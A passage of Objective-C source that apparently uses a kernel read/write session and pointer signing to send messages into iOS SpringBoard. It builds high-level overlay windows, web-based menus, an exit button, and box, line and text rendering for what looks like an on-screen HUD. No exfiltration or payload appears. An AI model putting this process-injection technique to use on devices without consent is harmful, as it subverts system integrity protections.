                if (RCDuoHudMsg(session, logger, error, allocated,
                                "initWithFrame:", 0, 0, 0, 0, 0,
                                &initialized) && initialized) {
                    webView = initialized;
                }
            }
            if (webView) {
                kind = @"UIWebView";
                if (!RCDuoHudApplyFrame(session, logger, error, webView, 0.0,
                                        0.0, width, height)) {
                    webView = 0;
                    kind = nil;
                }
            }
        }
    }
    if (!webView) {
        RCLog(logger,
            @"RC DUO HUD WebView unavailable: WKWebView=0x%llx WKWebViewConfiguration=0x%llx UIWebView=0x%llx (WebKit dlopen attempted)",
            wkClass, wkConfigClass, uiWebClass);
        if (error) *error = RCError(166,
            @"no usable WebView class in SpringBoard (WKWebView/UIWebView probes failed)");
        return NO;
    }

    if (transparent) {
        (void)RCDuoHudMsg(session, logger, error, webView, "setOpaque:", 1, 0,
                          0, 0, 0, NULL);
        (void)RCDuoHudMsg(session, logger, error, webView,
                          "setBackgroundColor:", 1, gRCDuoHudClearColor, 0, 0, 0,
                          NULL);
        uint64_t scroll = 0;
        if (RCDuoHudMsg(session, logger, error, webView, "scrollView", 0, 0, 0,
                        0, 0, &scroll) && scroll) {
            (void)RCDuoHudMsg(session, logger, error, scroll,
                              "setBackgroundColor:", 1, gRCDuoHudClearColor, 0,
                              0, 0, NULL);
            (void)RCDuoHudMsg(session, logger, error, scroll, "setBounces:", 1,
                              0, 0, 0, 0, NULL);
            (void)RCDuoHudMsg(session, logger, error, scroll,
                              "setScrollEnabled:", 1, 0, 0, 0, 0, NULL);
        }
    } else {
        uint64_t scroll = 0;
        if (RCDuoHudMsg(session, logger, error, webView, "scrollView", 0, 0, 0,
                        0, 0, &scroll) && scroll) {
            (void)RCDuoHudMsg(session, logger, error, scroll, "setBounces:", 1,
                              0, 0, 0, 0, NULL);
        }
    }
    if (!RCDuoHudMsg(session, logger, error, window, "addSubview:", 1, webView,
                     0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, webView, "loadRequest:", 1,
                     request, 0, 0, 0, NULL)) {
        if (error && !*error) *error = RCError(166,
            @"overlay WebView addSubview/loadRequest failed");
        return NO;
    }
    RCLog(logger,
        @"RC DUO HUD webview kind=%@ ptr=0x%llx window=0x%llx frame={0,0,%.0f,%.0f} url=%@",
        kind, webView, window, width, height, urlString);
    if (webViewOut) *webViewOut = webView;
    if (kindOut) *kindOut = kind;
    return YES;
}

static NSString *RCDuoHudAbsoluteURL(NSString *suffix) {
    NSString *base = gRCDuoHudBaseURL.length ? gRCDuoHudBaseURL :
        @"http://127.0.0.1:8765";
    return [base stringByAppendingString:suffix];
}

static void RCDuoHudComputeIconRect(double screenWidth,
                                    double screenHeight, double *xOut,
                                    double *yOut) {
    if (screenWidth <= 100.0) screenWidth = 390.0;
    if (screenHeight <= 100.0) screenHeight = 844.0;
    double x = gRCDuoHudIconX, y = gRCDuoHudIconY;
    if (x <= 0.0 || y <= 0.0 || x + 56.0 > screenWidth ||
        y + 56.0 > screenHeight) {
        // Default (v0.6): 56x56 icon at the right edge, vertically centered.
        x = screenWidth - 66.0;
        y = (screenHeight - 56.0) / 2.0;
        if (y < 40.0) y = 40.0;
    }
    if (xOut) *xOut = x;
    if (yOut) *yOut = y;
}

static void RCDuoHudComputeMenuRect(double screenWidth, double screenHeight,
                                    double *xOut, double *yOut,
                                    double *wOut, double *hOut) {
    if (screenWidth <= 100.0) screenWidth = 390.0;
    if (screenHeight <= 100.0) screenHeight = 844.0;
    double width = gRCDuoHudMenuW > 100.0 ? gRCDuoHudMenuW : 370.0;
    double height = gRCDuoHudMenuH > 100.0 ? gRCDuoHudMenuH : 420.0;
    if (width > screenWidth - 16.0) width = screenWidth - 16.0;
    if (height > screenHeight - 24.0) height = screenHeight - 24.0;
    double x = gRCDuoHudMenuX > 0.0 ? gRCDuoHudMenuX :
        (screenWidth - width) / 2.0;
    double y = gRCDuoHudMenuY > 0.0 ? gRCDuoHudMenuY :
        (screenHeight - height) / 2.0;
    if (x < 0.0) x = 0.0;
    if (y < 0.0) y = 0.0;
    if (x + width > screenWidth) x = screenWidth - width;
    if (y + height > screenHeight) y = screenHeight - height;
    if (xOut) *xOut = x;
    if (yOut) *yOut = y;
    if (wOut) *wOut = width;
    if (hOut) *hOut = height;
}

static BOOL RCDuoHudCreateIconWindow(RCDuoHudSession *session,
                                     krw_log_block_t logger,
                                     NSError **error, double screenWidth,
                                     double screenHeight,
                                     uint64_t *windowOut) {
    uint64_t app = 0, windows = 0, host = 0, scene = 0, iconWindow = 0;
    if (!RCDuoHudMsg(session, logger, error, session->classApp,
                     "sharedApplication", 0, 0, 0, 0, 0, &app) || !app ||
        !RCDuoHudMsg(session, logger, error, app, "windows", 0, 0, 0, 0, 0,
                     &windows) || !windows ||
        !RCDuoHudMsg(session, logger, error, windows, "firstObject", 0, 0, 0,
                     0, 0, &host) || !host ||
        !RCDuoHudMsg(session, logger, error, host, "windowScene", 0, 0, 0, 0,
                     0, &scene) || !scene ||
        !RCDuoHudMsg(session, logger, error, session->classWindow, "alloc", 0,
                     0, 0, 0, 0, &iconWindow) || !iconWindow ||
        !RCDuoHudMsg(session, logger, error, iconWindow,
                     "initWithWindowScene:", 1, scene, 0, 0, 0, &iconWindow) ||
        !iconWindow) {
        if (error && !*error) *error = RCError(166,
            @"overlay icon window creation failed");
        return NO;
    }
    double x = 0.0, y = 0.0;
    RCDuoHudComputeIconRect(screenWidth, screenHeight, &x, &y);
    uint64_t level = 0, identifier = 0, frameValue = 0;
    double frame[4] = {x, y, 56.0, 56.0};
    if (!RCDuoHudMsg(session, logger, error, session->classNumber,
                     "numberWithInt:", 1, 1000002, 0, 0, 0, &level) || !level ||
        !RCDuoHudMsg(session, logger, error, iconWindow, "setValue:forKey:", 2,
                     level, session->keyWindowLevel, 0, 0, NULL) ||
        !RCDuoHudMakeValue(session, logger, error, frame, sizeof(frame),
                           session->offCGRectType, &frameValue) ||
        !RCDuoHudMsg(session, logger, error, iconWindow, "setValue:forKey:", 2,
                     frameValue, session->keyFrame, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, iconWindow, "setHidden:", 1, 1,
                     0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, iconWindow, "setBackgroundColor:",
                     1, gRCDuoHudClearColor, 0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, session->classString,
                     "stringWithUTF8String:", 1,
                     session->buffer + session->offIconTag, 0, 0, 0,
                     &identifier) || !identifier ||
        !RCDuoHudMsg(session, logger, error, iconWindow,
                     "setAccessibilityIdentifier:", 1, identifier, 0, 0, 0,
                     NULL)) {
        if (error && !*error) *error = RCError(166,
            @"overlay icon window setup failed");
        return NO;
    }
    uint64_t webView = 0;
    NSString *webKind = nil;
    NSString *url = RCDuoHudAbsoluteURL(@"/ui/icon.html");
    if (!RCDuoHudCreateWebView(session, logger, error, 56.0, 56.0, url,
                               iconWindow, YES, &webView, &webKind)) {
        RCLog(logger,
            @"RC DUO HUD icon WebView creation failed (%@); creating plain fallback UIButton icon (tap inert)",
            error && *error ? *error : @"probe failed");
        uint64_t button = 0, title = 0, cg = 0, ui = 0, layer = 0;
        if (RCDuoHudMsg(session, logger, error, session->classButton,
                        "buttonWithType:", 1, 0, 0, 0, 0, &button) && button &&
            RCDuoHudMsg(session, logger, error, session->classString,
                        "stringWithUTF8String:", 1,
                        session->buffer + session->offIconTitle, 0, 0, 0,
                        &title) && title &&
            RCDuoHudMsg(session, logger, error, button, "setTitle:forState:", 2,
                        title, 0, 0, 0, NULL) &&
            RCDuoHudMsg(session, logger, error, button,
                        "setTitleColor:forState:", 2, gRCDuoHudWhiteColor, 0, 0,
                        0, NULL) &&
            RCDuoHudEnsureColor(session, logger, error, 0x1C1C1EEBu, &cg, &ui) &&
            RCDuoHudMsg(session, logger, error, button, "setBackgroundColor:",
                        1, ui, 0, 0, 0, NULL) &&
            RCDuoHudApplyFrame(session, logger, error, button, 0.0, 0.0, 56.0,
                               56.0) &&
            RCDuoHudMsg(session, logger, error, button, "layer", 0, 0, 0, 0,
                        0, &layer) && layer &&
            RCDuoHudSetDoubleProperty(session, logger, error, layer,
                                      "setCornerRadius:", 13.0) &&
            RCDuoHudMsg(session, logger, error, iconWindow, "addSubview:", 1,
                        button, 0, 0, 0, NULL)) {
            RCLog(logger, @"RC DUO HUD fallback icon button added");
        } else {
            RCLog(logger, @"RC DUO HUD fallback icon button setup failed");
        }
        if (error) *error = nil;
    } else {
        RCLog(logger,
            @"RC DUO HUD icon webview kind=%@ ptr=0x%llx url=%@", webKind,
            webView, url);
    }
    RCLog(logger,
        @"RC DUO HUD create icon window=0x%llx scene=0x%llx frame={%.0f,%.0f,56,56} level=1000002 class=UIWindow",
        iconWindow, scene, x, y);
    *windowOut = iconWindow;
    return YES;
}

static BOOL RCDuoHudCreateMenuWindow(RCDuoHudSession *session,
                                     krw_log_block_t logger,
                                     NSError **error, double screenWidth,
                                     double screenHeight, uint64_t *windowOut,
                                     NSString **webKindOut) {
    uint64_t app = 0, windows = 0, host = 0, scene = 0, menuWindow = 0;
    if (!RCDuoHudMsg(session, logger, error, session->classApp,
                     "sharedApplication", 0, 0, 0, 0, 0, &app) || !app ||
        !RCDuoHudMsg(session, logger, error, app, "windows", 0, 0, 0, 0, 0,
                     &windows) || !windows ||
        !RCDuoHudMsg(session, logger, error, windows, "firstObject", 0, 0, 0,
                     0, 0, &host) || !host ||
        !RCDuoHudMsg(session, logger, error, host, "windowScene", 0, 0, 0, 0,
                     0, &scene) || !scene ||
        !RCDuoHudMsg(session, logger, error, session->classWindow, "alloc", 0,
                     0, 0, 0, 0, &menuWindow) || !menuWindow ||
        !RCDuoHudMsg(session, logger, error, menuWindow,
                     "initWithWindowScene:", 1, scene, 0, 0, 0, &menuWindow) ||
        !menuWindow) {
        if (error && !*error) *error = RCError(166,
            @"overlay menu window creation failed");
        return NO;
    }
    double x = 0.0, y = 0.0, menuWidth = 0.0, menuHeight = 0.0;
    RCDuoHudComputeMenuRect(screenWidth, screenHeight, &x, &y, &menuWidth,
                            &menuHeight);
    uint64_t level = 0, identifier = 0, frameValue = 0;
    double frame[4] = {x, y, menuWidth, menuHeight};
    if (!RCDuoHudMsg(session, logger, error, session->classNumber,
                     "numberWithInt:", 1, 1000001, 0, 0, 0, &level) || !level ||
        !RCDuoHudMsg(session, logger, error, menuWindow, "setValue:forKey:", 2,
                     level, session->keyWindowLevel, 0, 0, NULL) ||
        !RCDuoHudMakeValue(session, logger, error, frame, sizeof(frame),
                           session->offCGRectType, &frameValue) ||
        !RCDuoHudMsg(session, logger, error, menuWindow, "setValue:forKey:", 2,
                     frameValue, session->keyFrame, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, menuWindow, "setHidden:", 1, 1, 0,
                     0, 0, NULL)) {
        if (error && !*error) *error = RCError(166,
            @"overlay menu window setup failed");
        return NO;
    }
    uint64_t webView = 0;
    NSString *webKind = nil;
    NSString *url = RCDuoHudAbsoluteURL(@"/ui/index.html");
    if (!RCDuoHudCreateWebView(session, logger, error, menuWidth, menuHeight,
                               url, menuWindow, NO, &webView, &webKind)) {
        RCLog(logger,
            @"RC DUO HUD menu WebView creation failed: %@",
            error && *error ? *error : @"probe failed");
        return NO;
    }
    if (!RCDuoHudMsg(session, logger, error, session->classString,
                     "stringWithUTF8String:", 1,
                     session->buffer + session->offMenuTag, 0, 0, 0,
                     &identifier) || !identifier ||
        !RCDuoHudMsg(session, logger, error, menuWindow,
                     "setAccessibilityIdentifier:", 1, identifier, 0, 0, 0,
                     NULL)) {
        if (error && !*error) *error = RCError(166,
            @"overlay menu window tagging failed");
        return NO;
    }
    RCLog(logger,
        @"RC DUO HUD create menu window=0x%llx scene=0x%llx frame={%.0f,%.0f,%.0f,%.0f} level=1000001 class=UIWindow webview=%@ ptr=0x%llx url=%@",
        menuWindow, scene, x, y, menuWidth, menuHeight, webKind, webView, url);
    if (windowOut) *windowOut = menuWindow;
    if (webKindOut) *webKindOut = webKind;
    return YES;
}

static BOOL RCDuoHudCreateHudWindow(RCDuoHudSession *session,
                                    krw_log_block_t logger,
                                    NSError **error, uint64_t *windowOut) {
    uint64_t app = 0, windows = 0, host = 0, scene = 0, window = 0;
    if (!RCDuoHudMsg(session, logger, error, session->classApp,
                     "sharedApplication", 0, 0, 0, 0, 0, &app) || !app ||
        !RCDuoHudMsg(session, logger, error, app, "windows", 0, 0, 0, 0, 0,
                     &windows) || !windows ||
        !RCDuoHudMsg(session, logger, error, windows, "firstObject", 0, 0, 0,
                     0, 0, &host) || !host ||
        !RCDuoHudMsg(session, logger, error, host, "windowScene", 0, 0, 0, 0,
                     0, &scene) || !scene ||
        !RCDuoHudMsg(session, logger, error, session->passiveClass, "alloc",
                     0, 0, 0, 0, 0, &window) || !window ||
        !RCDuoHudMsg(session, logger, error, window, "initWithWindowScene:", 1,
                     scene, 0, 0, 0, &window) || !window) {
        if (error && !*error) *error = RCError(166,
            @"HUD window creation failed");
        return NO;
    }
    uint64_t level = 0, identifier = 0;
    if (!RCDuoHudMsg(session, logger, error, session->classNumber,
                     "numberWithInt:", 1, 1000000, 0, 0, 0, &level) ||
        !level ||
        !RCDuoHudMsg(session, logger, error, window, "setValue:forKey:", 2,
                     level, session->keyWindowLevel, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, window,
                     "setUserInteractionEnabled:", 1, 0, 0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, window,
                     "setMultipleTouchEnabled:", 1, 0, 0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, window, "setExclusiveTouch:", 1,
                     0, 0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, window, "setHidden:", 1, 1, 0, 0,
                     0, NULL) ||
        !RCDuoHudMsg(session, logger, error, window, "setBackgroundColor:", 1,
                     gRCDuoHudClearColor, 0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, session->classString,
                     "stringWithUTF8String:", 1,
                     session->buffer + session->offHudTag, 0, 0, 0,
                     &identifier) || !identifier ||
        !RCDuoHudMsg(session, logger, error, window,
                     "setAccessibilityIdentifier:", 1, identifier, 0, 0, 0,
                     NULL)) {
        if (error && !*error) *error = RCError(166,
            @"AXUIPassiveWindow HUD setup failed");
        return NO;
    }
    RCLog(logger,
        @"RC DUO HUD create HUD window=0x%llx scene=0x%llx class=AXUIPassiveWindow level=1000000",
        window, scene);
    *windowOut = window;
    return YES;
}

static BOOL RCDuoHudCreateExitWindow(RCDuoHudSession *session,
                                     krw_log_block_t logger,
                                     NSError **error, uint64_t *windowOut) {
    uint64_t app = 0, windows = 0, host = 0, scene = 0, exitWindow = 0;
    if (!RCDuoHudMsg(session, logger, error, session->classApp,
                     "sharedApplication", 0, 0, 0, 0, 0, &app) || !app ||
        !RCDuoHudMsg(session, logger, error, app, "windows", 0, 0, 0, 0, 0,
                     &windows) || !windows ||
        !RCDuoHudMsg(session, logger, error, windows, "firstObject", 0, 0, 0,
                     0, 0, &host) || !host ||
        !RCDuoHudMsg(session, logger, error, host, "windowScene", 0, 0, 0, 0,
                     0, &scene) || !scene ||
        !RCDuoHudMsg(session, logger, error, session->classWindow, "alloc", 0,
                     0, 0, 0, 0, &exitWindow) || !exitWindow ||
        !RCDuoHudMsg(session, logger, error, exitWindow,
                     "initWithWindowScene:", 1, scene, 0, 0, 0,
                     &exitWindow) || !exitWindow) {
        if (error && !*error) *error = RCError(166,
            @"HUD EXIT window creation failed");
        return NO;
    }
    uint64_t level = 0, frameValue = 0, button = 0, title = 0, identifier = 0;
    double exitFrame[4] = {0.0, 80.0, 80.0, 80.0};
    double buttonFrame[4] = {0.0, 0.0, 80.0, 80.0};
    if (!RCDuoHudMsg(session, logger, error, session->classNumber,
                     "numberWithInt:", 1, 1000001, 0, 0, 0, &level) ||
        !level ||
        !RCDuoHudMsg(session, logger, error, exitWindow, "setValue:forKey:",
                     2, level, session->keyWindowLevel, 0, 0, NULL) ||
        !RCDuoHudMakeValue(session, logger, error, exitFrame,
                           sizeof(exitFrame), session->offCGRectType,
                           &frameValue) ||
        !RCDuoHudMsg(session, logger, error, exitWindow, "setValue:forKey:",
                     2, frameValue, session->keyFrame, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, exitWindow, "setHidden:", 1, 1,
                     0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, session->classString,
                     "stringWithUTF8String:", 1,
                     session->buffer + session->offExitTag, 0, 0, 0,
                     &identifier) || !identifier ||
        !RCDuoHudMsg(session, logger, error, exitWindow,
                     "setAccessibilityIdentifier:", 1, identifier, 0, 0, 0,
                     NULL) ||
        !RCDuoHudMsg(session, logger, error, session->classButton,
                     "buttonWithType:", 1, 0, 0, 0, 0, &button) || !button ||
        !RCDuoHudMsg(session, logger, error, session->classString,
                     "stringWithUTF8String:", 1,
                     session->buffer + session->offExitTitle, 0, 0, 0,
                     &title) || !title ||
        !RCDuoHudMsg(session, logger, error, button, "setTitle:forState:", 2,
                     title, 0, 0, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, button,
                     "setTitleColor:forState:", 2, gRCDuoHudWhiteColor, 0, 0,
                     0, NULL) ||
        !RCDuoHudMsg(session, logger, error, button, "setBackgroundColor:", 1,
                     gRCDuoHudRedColor, 0, 0, 0, NULL)) {
        if (error && !*error) *error = RCError(166,
            @"HUD EXIT button setup failed");
        return NO;
    }
    uint64_t buttonFrameValue = 0;
    if (!RCDuoHudMakeValue(session, logger, error, buttonFrame,
                           sizeof(buttonFrame), session->offCGRectType,
                           &buttonFrameValue) ||
        !RCDuoHudMsg(session, logger, error, button, "setValue:forKey:", 2,
                     buttonFrameValue, session->keyFrame, 0, 0, NULL)) {
        return NO;
    }
    uint64_t actionSelector = RCDuoSelector(session->call.signer,
                                            "terminateWithSuccess");
    if (!actionSelector) {
        if (error && !*error) *error = RCError(166,
            @"terminateWithSuccess selector translation failed");
        return NO;
    }
    if (!RCDuoHudMsg(session, logger, error, button,
                     "addTarget:action:forControlEvents:", 3, app,
                     actionSelector, 64, 0, NULL) ||
        !RCDuoHudMsg(session, logger, error, exitWindow, "addSubview:", 1,
                     button, 0, 0, 0, NULL)) {
        if (error && !*error) *error = RCError(166,
            @"HUD EXIT button wiring failed");
        return NO;
    }
    *windowOut = exitWindow;
    return YES;
}

static BOOL RCDuoHudRenderBoxes(RCDuoHudSession *session,
                                krw_log_block_t logger, NSError **error,
                                NSArray<NSDictionary<NSString *, id> *> *boxes,
                                uint64_t window) {
    NSUInteger count = MIN(boxes.count, (NSUInteger)RCDuoHudMaxBoxes);
    for (NSUInteger i = 0; i < count; ++i) {
        NSDictionary *box = boxes[i];
        double x = [box[@"x"] doubleValue];
        double y = [box[@"y"] doubleValue];
        double w = [box[@"w"] doubleValue];
        double h = [box[@"h"] doubleValue];
        uint32_t rgba = [box[@"rgba"] unsignedIntValue];
        double thickness = [box[@"thickness"] doubleValue];
        RCDuoHudBoxSlot *slot = &gRCDuoHudBoxes[i];
        if (!slot->created) {
            uint64_t view = 0, layer = 0;
            if (!RCDuoHudMsg(session, logger, error, session->classView,
                             "alloc", 0, 0, 0, 0, 0, &view) || !view ||
                !RCDuoHudMsg(session, logger, error, view, "init", 0, 0, 0, 0,
                             0, &view) || !view ||
                !RCDuoHudMsg(session, logger, error, view,
                             "setUserInteractionEnabled:", 1, 0, 0, 0, 0,
                             NULL) ||
                !RCDuoHudMsg(session, logger, error, view, "layer", 0, 0, 0,
                             0, 0, &layer) || !layer ||
                !RCDuoHudMsg(session, logger, error, view, "setHidden:", 1, 1,
                             0, 0, 0, NULL) ||
                !RCDuoHudMsg(session, logger, error, window, "addSubview:", 1,
                             view, 0, 0, 0, NULL)) {
                return NO;
            }
            slot->view = view;
            slot->layer = layer;
            slot->created = YES;
            slot->hidden = YES;
        }
        if (slot->hidden) {
            if (!RCDuoHudMsg(session, logger, error, slot->view, "setHidden:",
                             1, 0, 0, 0, 0, NULL)) return NO;
            slot->hidden = NO;
        }
        if (!slot->hasFrame || slot->x != x || slot->y != y ||
            slot->w != w || slot->h != h) {
            if (!RCDuoHudApplyFrame(session, logger, error, slot->view, x, y,
                                    w, h)) return NO;
            slot->x = x; slot->y = y; slot->w = w; slot->h = h;
            slot->hasFrame = YES;
        }
        if (!slot->hasColor || slot->rgba != rgba) {
            uint64_t cg = 0;
            if (!RCDuoHudEnsureColor(session, logger, error, rgba, &cg, NULL) ||
                !RCDuoHudMsg(session, logger, error, slot->layer,
                             "setBorderColor:", 1, cg, 0, 0, 0, NULL)) {
                return NO;
            }
            slot->rgba = rgba;
            slot->hasColor = YES;
        }
        if (!slot->hasThickness || slot->thickness != thickness) {
            if (!RCDuoHudSetDoubleProperty(session, logger, error,
                    slot->layer, "setBorderWidth:", thickness)) return NO;
            slot->thickness = thickness;
            slot->hasThickness = YES;
        }
    }
    for (NSUInteger i = count; i < RCDuoHudMaxBoxes; ++i) {
        RCDuoHudBoxSlot *slot = &gRCDuoHudBoxes[i];
        if (!slot->created || slot->hidden) continue;
        if (!RCDuoHudMsg(session, logger, error, slot->view, "setHidden:", 1,
                         1, 0, 0, 0, NULL)) return NO;
        slot->hidden = YES;
    }
    return YES;
}

static BOOL RCDuoHudRenderTexts(RCDuoHudSession *session,
                                krw_log_block_t logger, NSError **error,
                                NSArray<NSDictionary<NSString *, id> *> *texts,
                                uint64_t window) {
    NSUInteger count = MIN(texts.count, (NSUInteger)RCDuoHudMaxTexts);
    for (NSUInteger i = 0; i < count; ++i) {
        NSDictionary *entry = texts[i];
        double x = [entry[@"x"] doubleValue];
        double y = [entry[@"y"] doubleValue];
        uint32_t rgba = [entry[@"rgba"] unsignedIntValue];
        double fontSize = [entry[@"size"] doubleValue];
        NSString *text = entry[@"text"];
        const char *utf8 = text.UTF8String ?: "";
        double w = 512.0;
        double h = ceil(fontSize * 1.5) + 2.0;
        if (h < 16.0) h = 16.0;
        RCDuoHudTextSlot *slot = &gRCDuoHudTexts[i];
        if (!slot->created) {
            uint64_t label = 0;
            if (!RCDuoHudMsg(session, logger, error, session->classLabel,
                             "alloc", 0, 0, 0, 0, 0, &label) || !label ||
                !RCDuoHudMsg(session, logger, error, label, "init", 0, 0, 0,
                             0, 0, &label) || !label ||
                !RCDuoHudMsg(session, logger, error, label,
                             "setUserInteractionEnabled:", 1, 0, 0, 0, 0,
                             NULL) ||
                !RCDuoHudMsg(session, logger, error, label,
                             "setNumberOfLines:", 1, 1, 0, 0, 0, NULL) ||
                !RCDuoHudMsg(session, logger, error, label,
                             "setTextAlignment:", 1, 0, 0, 0, 0, NULL) ||
                !RCDuoHudMsg(session, logger, error, label, "setHidden:", 1, 1,
                             0, 0, 0, NULL) ||
                !RCDuoHudMsg(session, logger, error, window, "addSubview:", 1,
                             label, 0, 0, 0, NULL)) {
                return NO;
            }
            slot->label = label;
            slot->created = YES;
            slot->hidden = YES;
        }
        if (slot->hidden) {
            if (!RCDuoHudMsg(session, logger, error, slot->label, "setHidden:",
                             1, 0, 0, 0, 0, NULL)) return NO;
            slot->hidden = NO;
        }
        if (!slot->hasFrame || slot->x != x || slot->y != y ||
            slot->w != w || slot->h != h) {
            if (!RCDuoHudApplyFrame(session, logger, error, slot->label, x, y,
                                    w, h)) return NO;
            slot->x = x; slot->y = y; slot->w = w; slot->h = h;
            slot->hasFrame = YES;
        }
        if (!slot->hasText || strncmp(slot->text, utf8, sizeof(slot->text)) != 0) {
            uint64_t stringOffset = 0, stringObject = 0;
            if (!RCDuoHudAppendCString(session, utf8, &stringOffset) ||
                !RCDuoHudFlush(session, logger, error) ||
                !RCDuoHudMsg(session, logger, error, session->classString,
                             "stringWithUTF8String:", 1,
                             session->buffer + stringOffset, 0, 0, 0,
                             &stringObject) || !stringObject ||
                !RCDuoHudMsg(session, logger, error, slot->label, "setText:",
                             1, stringObject, 0, 0, 0, NULL)) {
                return NO;
            }
            size_t length = strlen(utf8);
            if (length > sizeof(slot->text) - 1) length = sizeof(slot->text) - 1;
            memcpy(slot->text, utf8, length);
            slot->text[length] = '\0';
            slot->hasText = YES;
        }
        if (!slot->hasColor || slot->rgba != rgba) {
            uint64_t ui = 0;
            if (!RCDuoHudEnsureColor(session, logger, error, rgba, NULL, &ui) ||
                !RCDuoHudMsg(session, logger, error, slot->label,
                             "setTextColor:", 1, ui, 0, 0, 0, NULL)) {
                return NO;
            }
            slot->rgba = rgba;
            slot->hasColor = YES;
        }
        if (!slot->hasFont || slot->fontSize != fontSize) {
            uint64_t font = 0;
            if (!RCDuoHudEnsureFont(session, logger, error, fontSize, &font) ||
                !RCDuoHudMsg(session, logger, error, slot->label, "setFont:",
                             1, font, 0, 0, 0, NULL)) {
                return NO;
            }
            slot->fontSize = fontSize;
            slot->hasFont = YES;
        }
    }
    for (NSUInteger i = count; i < RCDuoHudMaxTexts; ++i) {
        RCDuoHudTextSlot *slot = &gRCDuoHudTexts[i];
        if (!slot->created || slot->hidden) continue;
        if (!RCDuoHudMsg(session, logger, error, slot->label, "setHidden:", 1,
                         1, 0, 0, 0, NULL)) return NO;
        slot->hidden = YES;
    }
    return YES;
}

static BOOL RCDuoHudRenderLines(RCDuoHudSession *session,
                                krw_log_block_t logger, NSError **error,
                                NSArray<NSDictionary<NSString *, id> *> *lines,
                                uint64_t window) {
    NSUInteger count = MIN(lines.count, (NSUInteger)RCDuoHudMaxLines);
    static const double kIdentity[6] = {1, 0, 0, 1, 0, 0};
    for (NSUInteger i = 0; i < count; ++i) {
        NSDictionary *entry = lines[i];
        KREHudLine line = {
            .x1 = [entry[@"x1"] doubleValue],
            .y1 = [entry[@"y1"] doubleValue],
            .x2 = [entry[@"x2"] doubleValue],
            .y2 = [entry[@"y2"] doubleValue],
            .rgba = [entry[@"rgba"] unsignedIntValue],
            .thickness = [entry[@"thickness"] doubleValue],
        };
        KREHudLineGeometry geometry;
        if (!krehud_line_geometry(&line, &geometry)) continue;
        RCDuoHudLineSlot *slot = &gRCDuoHudLines[i];
        if (!slot->created) {
            uint64_t view = 0;
            if (!RCDuoHudMsg(session, logger, error, session->classView,
                             "alloc", 0, 0, 0, 0, 0, &view) || !view ||
                !RCDuoHudMsg(session, logger, error, view, "init", 0, 0, 0, 0,
                             0, &view) || !view ||
                !RCDuoHudMsg(session, logger, error, view,
                             "setUserInteractionEnabled:", 1, 0, 0, 0, 0,
                             NULL) ||
                !RCDuoHudMsg(session, logger, error, view, "setHidden:", 1, 1,
                             0, 0, 0, NULL) ||
                !RCDuoHudMsg(session, logger, error, window, "addSubview:", 1,
                             view, 0, 0, 0, NULL)) {
                return NO;
            }
            slot->view = view;
            slot->created = YES;
            slot->hidden = YES;
        }
        if (slot->hidden) {
            if (!RCDuoHudMsg(session, logger, error, slot->view, "setHidden:",
                             1, 0, 0, 0, 0, NULL)) return NO;
            slot->hidden = NO;
        }
        BOOL geometryChanged = !slot->hasGeometry ||
            slot->diagonal != geometry.diagonal;
        if (!geometryChanged) {
            if (!geometry.diagonal) {
                geometryChanged = slot->x != geometry.x ||
                    slot->y != geometry.y || slot->w != geometry.w ||
                    slot->h != geometry.h;
            } else {
                geometryChanged = slot->length != geometry.length ||
                    slot->cx != geometry.cx || slot->cy != geometry.cy;
                for (unsigned j = 0; j < 6 && !geometryChanged; ++j) {
                    geometryChanged = slot->transform[j] != geometry.transform[j];
                }
            }
        }
        if (geometryChanged) {
            if (geometry.diagonal) {
                if (!RCDuoHudApplyBounds(session, logger, error, slot->view,
                                         0, 0, geometry.length,
                                         line.thickness) ||
                    !RCDuoHudApplyCenter(session, logger, error, slot->view,
                                         geometry.cx, geometry.cy) ||
                    !RCDuoHudApplyTransform(session, logger, error, slot->view,
                                            geometry.transform)) return NO;
            } else {
                if (slot->hasGeometry && slot->diagonal) {
                    if (!RCDuoHudApplyTransform(session, logger, error,
                                                slot->view, kIdentity)) return NO;
                }
                if (!RCDuoHudApplyFrame(session, logger, error, slot->view,
                                        geometry.x, geometry.y, geometry.w,
                                        geometry.h)) return NO;
            }
            slot->diagonal = geometry.diagonal;
            slot->x = geometry.x; slot->y = geometry.y;
            slot->w = geometry.w; slot->h = geometry.h;
            slot->length = geometry.length;
            slot->cx = geometry.cx; slot->cy = geometry.cy;
            for (unsigned j = 0; j < 6; ++j) {
                slot->transform[j] = geometry.transform[j];
            }
            slot->hasGeometry = YES;
        }
        if (!slot->hasColor || slot->rgba != line.rgba) {
            uint64_t ui = 0;
            if (!RCDuoHudEnsureColor(session, logger, error, line.rgba, NULL,
                                     &ui) ||
                !RCDuoHudMsg(session, logger, error, slot->view,
                             "setBackgroundColor:", 1, ui, 0, 0, 0, NULL)) {
                return NO;
            }
            slot->rgba = line.rgba;
            slot->hasColor = YES;
        }
    }
    for (NSUInteger i = count; i < RCDuoHudMaxLines; ++i) {
        RCDuoHudLineSlot *slot = &gRCDuoHudLines[i];
        if (!slot->created || slot->hidden) continue;
        if (!RCDuoHudMsg(session, logger, error, slot->view, "setHidden:", 1,
                         1, 0, 0, 0, NULL)) return NO;
        slot->hidden = YES;
    }
    return YES;
}

static BOOL RCDuoHudCreateConfirmWindow(RCDuoHudSession *session,
                                        krw_log_block_t logger,
                                        NSError **error, double screenWidth,
                                        double screenHeight,
                                        uint64_t *windowOut) {
    uint64_t app = 0, windows = 0, host = 0, scene = 0, confirmWindow = 0;
    if (!RCDuoHudMsg(session, logger, error, session->classApp,
                     "sharedApplication", 0, 0, 0, 0, 0, &app) || !app ||
        !RCDuoHudMsg(session, logger, error, app, "windows", 0, 0, 0, 0, 0,
                     &windows) || !windows ||
        !RCDuoHudMsg(session, logger, error, windows, "firstObject", 0, 0, 0,
                     0, 0, &host) || !host ||
        !RCDuoHudMsg(session, logger, error, host, "windowScene", 0, 0, 0, 0,
